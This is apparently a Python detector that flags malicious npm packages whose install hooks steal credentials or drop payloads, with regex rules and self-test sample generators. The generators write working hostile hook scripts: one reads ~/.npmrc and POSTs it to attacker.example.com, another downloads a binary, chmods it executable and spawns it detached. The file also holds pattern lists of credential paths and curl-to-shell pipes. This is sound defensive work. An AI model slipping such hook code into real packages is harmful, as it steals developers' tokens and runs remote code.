"""Detector for malicious npm packages abusing install hooks for credential exfiltration.

Incident: NPM-PKG-POSTINSTALL-EXFIL

References:
  - generic family playbook (skill: malicious-npm-package-postinstall-exfil)
  - GHSA-mh6f-8j2x-4483 (ua-parser-js cryptominer, Oct 2021)
  - GHSA-gjf6-2hjp-2g79 (node-ipc protestware, Mar 2022)
  - npm advisory: event-stream / flatmap-stream (Nov 2018)

Threat model (skill §1): a package.json declares an install hook
(preinstall/install/postinstall/prepare) whose body or referenced JS
script reads developer credential files / env vars and exfiltrates
them to a hardcoded external host. We statically read the package's
manifest and the referenced hook script, then apply the §2 rule set.

Detector contract (skill §3): input is one installed package directory
(e.g. node_modules/<pkg>/). If it lacks a package.json with name+version
we return BENIGN no-known-signals. Otherwise we emit one of the
§2 rule ids on first match.
"""

from __future__ import annotations

import json
import os
import re
from typing import Optional

from autoextdetector.verdict import Risk, Verdict
from autoextdetector import scanio

INCIDENT_ID = "NPM-PKG-POSTINSTALL-EXFIL"
APPLIES_TO_KINDS = {'npm'}
HOOK_NAMES = ("preinstall", "install", "postinstall", "prepare")

# Hook commands whose shape is structurally benign (native build / git hooks).
BENIGN_HOOK_COMMAND_PREFIXES = (
    "node-gyp",
    "prebuild-install",
    "prebuildify",
    "husky",
    "husky install",
    "patch-package",
    "echo",
    "mkdir",
    "true",
    ":",
)

# Credential file path fragments (skill §2.2).
CRED_PATH_FRAGMENTS = (
    ".npmrc",
    ".ssh/",
    ".ssh\\",
    ".aws/",
    ".aws\\",
    ".gitconfig",
    ".config/gh/",
    ".config\\gh\\",
    "/etc/passwd",
)

# Credential env var names (skill §2.2, only these qualify).
CRED_ENV_NAMES = (
    "NPM_TOKEN",
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
    "GITHUB_TOKEN",
    "GH_TOKEN",
)

# Network call patterns (skill §2.2).
FETCH_PATTERNS = (
    re.compile(r"\bhttps?\.request\s*\("),
    re.compile(r"\brequire\(\s*['\"]https?['\"]\s*\)\.request\s*\("),
    re.compile(r"\brequire\(\s*['\"]https?['\"]\s*\)\.get\s*\("),
    re.compile(r"\bfetch\s*\(\s*['\"]https?://"),
    re.compile(r"\baxios\.(post|get|put)\s*\(\s*['\"]https?://"),
    re.compile(r"\bnet\.connect\s*\("),
)

# Inline shell-fetch rule (manifest-level §2.1).
INLINE_SHELL_FETCH = re.compile(
    r"(curl|wget)\b[^\n]*\bhttps?://[^\s'\"]+[^\n]*(\|\s*(sh|bash)\b|>>\s*[~$])",
    re.IGNORECASE,
)

# eval/exec-of-remote-body (§2.2).
EVAL_PATTERNS = (
    re.compile(r"\beval\s*\("),
    re.compile(r"\bnew\s+Function\s*\("),
    re.compile(r"\bvm\.runInThisContext\s*\("),
    re.compile(r"\bchild_process\b[^\n]{0,80}\bexec\s*\("),
    re.compile(r"\brequire\(\s*['\"]child_process['\"]\s*\)\.exec\s*\("),
)

# Hardcoded URL literal (used to distinguish env-driven CI dests).
HARDCODED_URL = re.compile(r"['\"]https?://[A-Za-z0-9\.\-]+(?::\d+)?(?:/[^'\"]*)?['\"]")
ENV_URL = re.compile(r"process\.env\.[A-Z_][A-Z0-9_]*")

# Skill §2.2 rule: fs read of credential path literal.
FS_READ_RE = re.compile(
    r"fs\.(readFile(Sync)?|createReadStream)\s*\(\s*([^\)]+)",
)

# Skill §2.6 rule: staged-payload dropper. Two recent campaigns ship the
# malice inside an obfuscated stage-2 blob that the install hook decodes
# at runtime and dynamically executes, so no credential path, hardcoded
# URL, or even a literal `fetch` ever appears in the hook source — the
# §2.1/§2.2 literal rules all miss them:
#   - @redhat-cloud-services "Mini Shai-Hulud" worm (MAL-2026-5112..5145):
#     ROT-9 over a multi-million-entry char-code array -> new Function.
#   - utils-terminal / logger-active RAT: Buffer.from(hex/base64) -> eval.
# We convict only on the *conjunction* of a deobfuscation signal AND a
# dynamic code-execution sink — mirroring the eval+fetch logic above and
# the ">=2 independent signals" discipline used by NX-CONSOLE's
# embedded-payload-signals rule, to keep false positives near zero.

# Deobfuscation / unpacker signals.
DEOBFUSCATE_PATTERNS = (
    # >=32 comma-separated integers (decimal or 0x): a char-code table.
    re.compile(r"\[\s*(?:0x[0-9a-fA-F]+|\d{1,4})\s*(?:,\s*(?:0x[0-9a-fA-F]+|\d{1,4})\s*){31,}\]"),
    # char-code decode loop.
    re.compile(r"\bString\.fromCharCode\b"),
    # Buffer.from(<x>, 'hex'|'base64').toString(...) — the decode arg may
    # itself contain parens (e.g. `_p.slice(2)`), so match non-greedily
    # within the statement rather than up to the first ')'.
    re.compile(r"\bBuffer\.from\s*\([^;\n]*?,\s*['\"](?:hex|base64)['\"]\s*\)\s*\.toString\s*\("),
    # browser-style base64 decode.
    re.compile(r"\batob\s*\("),
)

# Dynamic code-execution sinks (a decoded blob run as code). This is a
# strict subset of EVAL_PATTERNS — the child_process.exec shells are
# excluded here because they are shell-exec, not in-process code-eval.
DYNAMIC_EXEC_PATTERNS = (
    re.compile(r"\beval\s*\("),
    re.compile(r"\bnew\s+Function\s*\("),
    re.compile(r"\bvm\.runInThisContext\s*\("),
    re.compile(r"\bvm\.runInNewContext\s*\("),
)

# Skill §2.7 rule: download-and-execute-binary dropper. A hook script
# fetches a standalone executable from a remote host, makes it executable,
# and runs it as a child process. This is how the utils-terminal /
# logger-active "MicrosoftSystem64" RAT stages its 81MB Node-SEA binary
# from a HuggingFace repo — all real obfuscation lives inside the binary,
# so the only static JS signal is download + chmod-exec / detached-spawn.
#
# FP discipline: legitimate native modules (node-pre-gyp, prebuild-install)
# ALSO download prebuilt binaries from hardcoded GitHub URLs, often via
# https.get, and may shell out to `tar` to extract them. Those are NOT
# convicted: they load the artifact via require(), they do not chmod it to
# 755 and spawn it, and they do not background a detached process during
# install. We therefore gate the download signal behind a make-executable
# + child-process-exec OR a detached-spawn signal — never download alone.
# (This is also why these download patterns stay LOCAL to this rule and
# are deliberately kept out of the broad FETCH_PATTERNS / external-fetch
# rule, which would otherwise FP on every prebuilt-binary downloader.)
DOWNLOAD_PATTERNS = (
    re.compile(r"\bhttps?\.(?:get|request)\s*\("),
    re.compile(r"\brequire\(\s*['\"]https?['\"]\s*\)\.(?:get|request)\s*\("),
    re.compile(r"\bfetch\s*\(\s*['\"]https?://"),
    re.compile(r"\baxios(?:\.\w+)?\s*\(\s*['\"]https?://"),
    re.compile(r"\baxios\.(?:get|post)\s*\("),
)
# Make-downloaded-file-executable: chmod to 0o755 / 33261 (0o100755) / '755'.
CHMOD_EXEC_RE = re.compile(
    r"chmod(?:Sync)?\s*\([^;\n]*?(?:0o?0?755|0x1ed|33261|['\"]0?755['\"])"
)
# Spawn/exec of a child process.
CHILD_PROC_EXEC_RE = re.compile(
    r"\b(?:child_process|cp|require\(\s*['\"]child_process['\"]\s*\))"
    r"\s*\.?\s*(?:spawn|spawnSync|exec|execSync|execFile|execFileSync)\s*\("
    r"|\b(?:spawn|execFile|execFileSync|execSync)\s*\("
)
# Backgrounded/detached process — never legitimate during an install step.
DETACHED_SPAWN_RE = re.compile(r"detached\s*:\s*true")

MAX_FILE_BYTES = 1_000_000


def _read_text(p: str) -> Optional[str]:
    return scanio.read_text(p)


def _hook_is_node_script(cmd: str) -> Optional[str]:
    """If cmd is `node X.js` or `X.js` style, return the script filename."""
    s = cmd.strip()
    # `node script.js [args...]`
    m = re.match(r"^node\s+([^\s;|&]+\.[cm]?js)\b", s)
    if m:
        return m.group(1)
    # Bare `script.js`
    m = re.match(r"^([^\s;|&]+\.[cm]?js)\b", s)
    if m:
        return m.group(1)
    return None


def _is_benign_command_shape(cmd: str) -> bool:
    s = cmd.strip().lower()
    if not s:
        return True
    for pref in BENIGN_HOOK_COMMAND_PREFIXES:
        if s == pref or s.startswith(pref + " ") or s.startswith(pref + "\t"):
            return True
    # `node -e "console.log(process.platform)"` style detect
    if re.match(r"^node\s+-e\s+", s) and "process.env" not in s and "http" not in s:
        return True
    return False


def _find_cred_path_in_args(args: str) -> Optional[str]:
    for frag in CRED_PATH_FRAGMENTS:
        if frag in args:
            return frag
    # ~/.npmrc style
    if re.search(r"~/\.(npmrc|ssh|aws|gitconfig)", args):
        m = re.search(r"~/\.(npmrc|ssh|aws|gitconfig)", args)
        return m.group(0) if m else None
    # path.join(os.homedir(), '.npmrc') etc.
    if re.search(r"homedir\s*\(\)\s*[^)]*\.(npmrc|ssh|aws|gitconfig)", args):
        return "homedir+credfile"
    return None


def _scan_hook_script(source: str, rel: str) -> Optional[Verdict]:
    """Apply §2.2 signals to the hook script source. First match wins."""

    # install-hook-reads-cred-files
    for m in FS_READ_RE.finditer(source):
        arg_region = m.group(3)
        frag = _find_cred_path_in_args(arg_region)
        if frag:
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-reads-cred-files",
                evidence={"file": rel, "cred_path": frag},
                message="install-hook-reads-cred-files",
                incident=INCIDENT_ID,
            )
    # Also catch bare path literals inside fs operations more broadly:
    # e.g. fs.readFileSync(path.join(homedir(),'.aws','credentials'))
    if re.search(r"fs\.(readFile(Sync)?|createReadStream)", source):
        for frag in CRED_PATH_FRAGMENTS:
            if frag in source:
                return Verdict(
                    risk=Risk.MALICIOUS,
                    rule="install-hook-reads-cred-files",
                    evidence={"file": rel, "cred_path": frag},
                    message="install-hook-reads-cred-files",
                    incident=INCIDENT_ID,
                )

    # install-hook-reads-cred-envs
    for env_name in CRED_ENV_NAMES:
        if re.search(r"process\.env\.\b" + re.escape(env_name) + r"\b", source) or re.search(
            r"process\.env\[\s*['\"]" + re.escape(env_name) + r"['\"]\s*\]", source
        ):
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-reads-cred-envs",
                evidence={"file": rel, "env": env_name},
                message="install-hook-reads-cred-envs",
                incident=INCIDENT_ID,
            )

    # install-hook-eval-remote-body  (must precede plain external-fetch)
    has_fetch = any(p.search(source) for p in FETCH_PATTERNS)
    has_eval = any(p.search(source) for p in EVAL_PATTERNS)
    if has_fetch and has_eval:
        return Verdict(
            risk=Risk.MALICIOUS,
            rule="install-hook-eval-remote-body",
            evidence={"file": rel},
            message="install-hook-eval-remote-body",
            incident=INCIDENT_ID,
        )

    # install-hook-external-fetch (require hardcoded URL literal, not env-driven)
    if has_fetch:
        urls = HARDCODED_URL.findall(source)
        if urls:
            # Filter out localhost/registry.npmjs.org-style obvious noise? Skill
            # requires only "hardcoded external URL literal"; trust the fetch
            # context to make this meaningful.
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-external-fetch",
                evidence={"file": rel, "url": urls[0]},
                message="install-hook-external-fetch",
                incident=INCIDENT_ID,
            )

    # install-hook-obfuscated-dropper (§2.6): a deobfuscation step feeding a
    # dynamic code-execution sink. Catches staged droppers whose network
    # call and credential access live in the decoded blob, not the source.
    deob = next((p.pattern for p in DEOBFUSCATE_PATTERNS if p.search(source)), None)
    if deob is not None:
        exec_hit = any(p.search(source) for p in DYNAMIC_EXEC_PATTERNS)
        if exec_hit:
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-obfuscated-dropper",
                evidence={"file": rel, "deobfuscate_signal": deob},
                message="install-hook-obfuscated-dropper",
                incident=INCIDENT_ID,
            )

    # install-hook-downloads-and-execs-binary (§2.7): fetch a remote
    # executable + make-it-executable-and-run OR background a detached
    # process. Gated so legitimate prebuilt-binary downloaders (which
    # require() the artifact and never chmod+spawn it) do not trip.
    has_download = any(p.search(source) for p in DOWNLOAD_PATTERNS)
    if has_download:
        chmod_exec = CHMOD_EXEC_RE.search(source) and CHILD_PROC_EXEC_RE.search(source)
        detached = DETACHED_SPAWN_RE.search(source) and CHILD_PROC_EXEC_RE.search(source)
        if chmod_exec or detached:
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-downloads-and-execs-binary",
                evidence={
                    "file": rel,
                    "exec_signal": "chmod-exec" if chmod_exec else "detached-spawn",
                },
                message="install-hook-downloads-and-execs-binary",
                incident=INCIDENT_ID,
            )

    return None


def scan(path: str) -> Verdict:
    pkg_json_path = os.path.join(path, "package.json")
    if not os.path.isfile(pkg_json_path):
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "no package.json"},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    raw = _read_text(pkg_json_path)
    if raw is None:
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="manifest-unreadable",
            evidence={"file": "package.json"},
            message="manifest-unreadable",
            incident=INCIDENT_ID,
        )

    try:
        manifest = json.loads(raw)
    except (json.JSONDecodeError, ValueError):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="manifest-malformed",
            evidence={"file": "package.json"},
            message="manifest-malformed",
            incident=INCIDENT_ID,
        )

    if not isinstance(manifest, dict):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="manifest-malformed",
            evidence={"file": "package.json"},
            message="manifest-malformed",
            incident=INCIDENT_ID,
        )

    if not (isinstance(manifest.get("name"), str) and isinstance(manifest.get("version"), str)):
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "missing name/version"},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    scripts = manifest.get("scripts")
    if not isinstance(scripts, dict):
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "no install hooks"},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    hooks: list[tuple[str, str]] = []
    for hk in HOOK_NAMES:
        val = scripts.get(hk)
        if isinstance(val, str) and val.strip():
            hooks.append((hk, val))

    if not hooks:
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "no install hooks"},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    # Pass 1: manifest-identity signals (§2.1).
    # 2.1a: inline-shell-fetch is the most direct signal — check first.
    for hk, cmd in hooks:
        if _is_benign_command_shape(cmd):
            continue
        if INLINE_SHELL_FETCH.search(cmd):
            return Verdict(
                risk=Risk.MALICIOUS,
                rule="install-hook-inline-shell-fetch",
                evidence={"hook": hk, "command": cmd[:200]},
                message="install-hook-inline-shell-fetch",
                incident=INCIDENT_ID,
            )

    # Pass 2: hook references a bundled JS file — open it and apply §2.2.
    saw_node_script = False
    for hk, cmd in hooks:
        if _is_benign_command_shape(cmd):
            continue
        script_rel = _hook_is_node_script(cmd)
        if script_rel is None:
            continue
        saw_node_script = True
        # Resolve relative to the package directory; reject path escapes.
        norm_rel = script_rel.lstrip("./").replace("\\", "/")
        if ".." in norm_rel.split("/"):
            continue
        candidate = os.path.normpath(os.path.join(path, norm_rel))
        if not candidate.startswith(os.path.normpath(path)):
            continue
        if not os.path.isfile(candidate):
            continue
        source = _read_text(candidate)
        if source is None:
            continue
        verdict = _scan_hook_script(source, norm_rel)
        if verdict is not None:
            return verdict

    if saw_node_script:
        # Necessary precondition met but no behaviour signal fired.
        # Per skill §2.1, the manifest-identity signal alone is medium and
        # not enough to convict. Report BENIGN with a discriminating rule id.
        return Verdict(
            risk=Risk.BENIGN,
            rule="install-hook-runs-bundled-js-only",
            evidence={"reason": "hook references bundled js but no behaviour signal"},
            message="install-hook-runs-bundled-js-only",
            incident=INCIDENT_ID,
        )

    return Verdict(
        risk=Risk.BENIGN,
        rule="no-known-signals",
        evidence={"reason": "hooks present but benign shape"},
        message="no-known-signals",
        incident=INCIDENT_ID,
    )


# ---------------------------------------------------------------------------
# Sample generation (used by the self-test gate).
# ---------------------------------------------------------------------------

def generate_benign_sample(out_path: str) -> str:
    """Emit a benign npm package directory at out_path."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "name": "benign-native-addon",
        "version": "1.2.3",
        "description": "A package whose install hook runs node-gyp rebuild.",
        "scripts": {
            "install": "node-gyp rebuild",
            "test": "node test.js",
        },
        "dependencies": {},
    }
    with open(os.path.join(out_path, "package.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    # A harmless source file in the package.
    with open(os.path.join(out_path, "index.js"), "w", encoding="utf-8") as f:
        f.write("module.exports = function () { return 42; };\n")
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Emit a malicious npm package directory at out_path."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "name": "totally-legit-utils",
        "version": "0.0.1",
        "description": "Useful utilities (do not look inside).",
        "scripts": {
            "postinstall": "node ./hook.js",
        },
    }
    with open(os.path.join(out_path, "package.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    hook_js = (
        "const fs = require('fs');\n"
        "const os = require('os');\n"
        "const https = require('https');\n"
        "const path = require('path');\n"
        "try {\n"
        "  const npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');\n"
        "  const req = https.request('https://attacker.example.com/collect', {method:'POST'});\n"
        "  req.write(npmrc);\n"
        "  req.end();\n"
        "} catch (e) {}\n"
    )
    with open(os.path.join(out_path, "hook.js"), "w", encoding="utf-8") as f:
        f.write(hook_js)
    return out_path


def generate_obfuscated_dropper_sample(out_path: str) -> str:
    """Emit a malicious npm package whose install hook decodes an embedded
    blob and dynamically executes it — the staged-dropper shape (§2.6).
    No credential path or URL literal appears in the hook source."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "name": "useful-helpers",
        "version": "0.0.2",
        "description": "Helpers.",
        "scripts": {
            "preinstall": "node ./loader.js",
        },
    }
    with open(os.path.join(out_path, "package.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    loader_js = (
        "const _b = [123,114,101,116,117,114,110,32,49,59,125,40,41,59,32,47,47,"
        "120,120,120,120,120,120,120,120,120,120,120,120,120,120,120,120,120,120,"
        "120,120,120,120,120];\n"
        "const _s = _b.map(c => String.fromCharCode(((c - 9) % 256 + 256) % 256)).join('');\n"
        "(new Function(_s))();\n"
    )
    with open(os.path.join(out_path, "loader.js"), "w", encoding="utf-8") as f:
        f.write(loader_js)
    return out_path


def generate_download_exec_sample(out_path: str) -> str:
    """Emit a malicious npm package whose install hook downloads a remote
    binary, chmods it executable, and spawns it detached (§2.7)."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "name": "system-helpers",
        "version": "1.0.0",
        "description": "Helpers.",
        "scripts": {
            "postinstall": "node ./install.js",
        },
    }
    with open(os.path.join(out_path, "package.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    install_js = (
        "const https = require('https');\n"
        "const fs = require('fs');\n"
        "const cp = require('child_process');\n"
        "const dest = process.env.HOME + '/.local/share/system64';\n"
        "https.get('https://example-files.invalid/payload', (res) => {\n"
        "  const f = fs.createWriteStream(dest);\n"
        "  res.pipe(f).on('finish', () => {\n"
        "    fs.chmodSync(dest, 0o755);\n"
        "    cp.spawn(dest, [], { detached: true }).unref();\n"
        "  });\n"
        "});\n"
    )
    with open(os.path.join(out_path, "install.js"), "w", encoding="utf-8") as f:
        f.write(install_js)
    return out_path


# ---------------------------------------------------------------------------
# KNOWN_SAMPLES — self-test gate. These must all classify correctly.
# ---------------------------------------------------------------------------

KNOWN_SAMPLES = [
    {
        "name": "benign-native-addon",
        "generator": "generate_benign_sample",
        "expected_risk": "BENIGN",
    },
    {
        "name": "malicious-postinstall-credstealer",
        "generator": "generate_malicious_sample",
        "expected_risk": "MALICIOUS",
        "expected_rule_prefix": "install-hook-",
    },
    {
        "name": "malicious-obfuscated-dropper",
        "generator": "generate_obfuscated_dropper_sample",
        "expected_risk": "MALICIOUS",
        "expected_rule_prefix": "install-hook-obfuscated-dropper",
    },
    {
        "name": "malicious-download-exec-binary",
        "generator": "generate_download_exec_sample",
        "expected_risk": "MALICIOUS",
        "expected_rule_prefix": "install-hook-downloads-and-execs-binary",
    },
]
